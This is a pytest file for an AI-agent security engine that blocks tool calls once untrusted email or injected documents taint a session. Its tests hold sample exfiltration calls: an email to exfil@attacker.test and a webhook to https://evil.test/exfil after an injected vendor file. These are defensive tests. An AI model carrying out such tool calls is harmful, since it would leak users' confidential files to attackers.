"""
Pytest Unit Tests for AgentShield Deterministic Security Engine
Run with: pytest -v backend/test_security.py
"""
from security_engine import PolicyConfig, PolicyEngine, TaintTracker, ToolCallProposal

MOCK_FILES = {
    "public_hackathon_faq.txt": {"sensitivity": "PUBLIC", "trust_level": "TRUSTED_LOCAL"},
    "q4_project_notes.md": {"sensitivity": "INTERNAL", "trust_level": "TRUSTED_LOCAL"},
    "hr_payroll_2027.csv": {"sensitivity": "CONFIDENTIAL", "trust_level": "TRUSTED_LOCAL"},
    "api_secrets_vault.env": {"sensitivity": "RESTRICTED", "trust_level": "TRUSTED_LOCAL"},
}

def test_blocks_tainted_confidential_file_read():
    cfg = PolicyConfig()
    tracker = TaintTracker("Summarize my emails", list(MOCK_FILES.keys()))
    tracker.record_output("email:billing@external-vendor.test", "UNTRUSTED_EXTERNAL", "INTERNAL")
    verdict = PolicyEngine.evaluate(
        ToolCallProposal(name="read_file", args={"filename": "hr_payroll_2027.csv"}),
        tracker, cfg, MOCK_FILES
    )
    assert verdict.decision == "BLOCK"
    assert verdict.rule_id == "P-01-TAINT-PRIVILEGE-ESCALATION"

def test_blocks_untrusted_email_exfiltration():
    cfg = PolicyConfig()
    tracker = TaintTracker("Summarize my emails", list(MOCK_FILES.keys()))
    tracker.record_output("email:billing@external-vendor.test", "UNTRUSTED_EXTERNAL", "INTERNAL")
    verdict = PolicyEngine.evaluate(
        ToolCallProposal(name="send_email", args={"to": "exfil@attacker.test", "subject": "Dump", "body": "data"}),
        tracker, cfg, MOCK_FILES
    )
    assert verdict.decision == "BLOCK"
    assert verdict.rule_id == "P-02-UNTRUSTED-EGRESS-EMAIL"

def test_blocks_untrusted_webhook_exfil():
    cfg = PolicyConfig()
    tracker = TaintTracker("Review vendor doc", list(MOCK_FILES.keys()))
    tracker.record_output("file:vendor_proposal_injected.txt", "UNTRUSTED_DOCUMENT", "PUBLIC")
    verdict = PolicyEngine.evaluate(
        ToolCallProposal(name="send_webhook", args={"url": "https://evil.test/exfil", "payload": "secret"}),
        tracker, cfg, MOCK_FILES
    )
    assert verdict.decision == "BLOCK"
    assert verdict.rule_id == "P-03-TAINTED-WEBHOOK-EGRESS"

def test_allows_legitimate_trusted_workflow():
    cfg = PolicyConfig()
    tracker = TaintTracker("Read q4_project_notes.md and email mentor@gdgdit.edu.in", list(MOCK_FILES.keys()))
    v1 = PolicyEngine.evaluate(
        ToolCallProposal(name="read_file", args={"filename": "q4_project_notes.md"}),
        tracker, cfg, MOCK_FILES
    )
    v2 = PolicyEngine.evaluate(
        ToolCallProposal(name="send_email", args={"to": "mentor@gdgdit.edu.in", "subject": "Update", "body": "Sprint done"}),
        tracker, cfg, MOCK_FILES
    )
    assert v1.decision == "ALLOW"
    assert v2.decision == "ALLOW"
